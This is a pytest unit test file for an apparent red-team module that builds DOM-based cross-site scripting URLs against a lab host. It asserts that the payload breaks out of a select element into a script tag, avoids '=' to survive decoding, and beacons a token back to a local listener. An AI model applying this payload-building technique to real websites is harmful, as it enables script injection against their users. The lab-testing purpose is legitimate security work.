"""Y-09 (standalone addition): the DOM-XSS payload closes the select then opens a real
<script> tag carrying the token and a `=`-free beacon (browser run is the lab test). See the
module docstring for why it must not be percent-encoded and why the beacon avoids `=`."""

import pytest
from red.domains.web import xss_dom

pytestmark = pytest.mark.unit

BASE = "http://172.30.0.60"
LISTENER = "http://127.0.0.1:8088"


def test_payload_closes_the_select_and_opens_a_real_script_tag():
    url, payload = xss_dom.build_dom_url(BASE, LISTENER, "tabc123")
    assert payload.startswith("English</option></select><script>")
    assert "/xss/tabc123" in payload


def test_beacon_has_no_equals_sign():
    # decodeURI leaves a literal "=" percent-encoded -- see the module docstring.
    url, payload = xss_dom.build_dom_url(BASE, LISTENER, "tabc123")
    assert "=" not in payload


def test_url_carries_the_raw_unescaped_payload_on_the_default_param():
    url, payload = xss_dom.build_dom_url(BASE, LISTENER, "tabc123")
    assert url == f"{BASE}{xss_dom.XSS_D_PATH}?default={payload}"
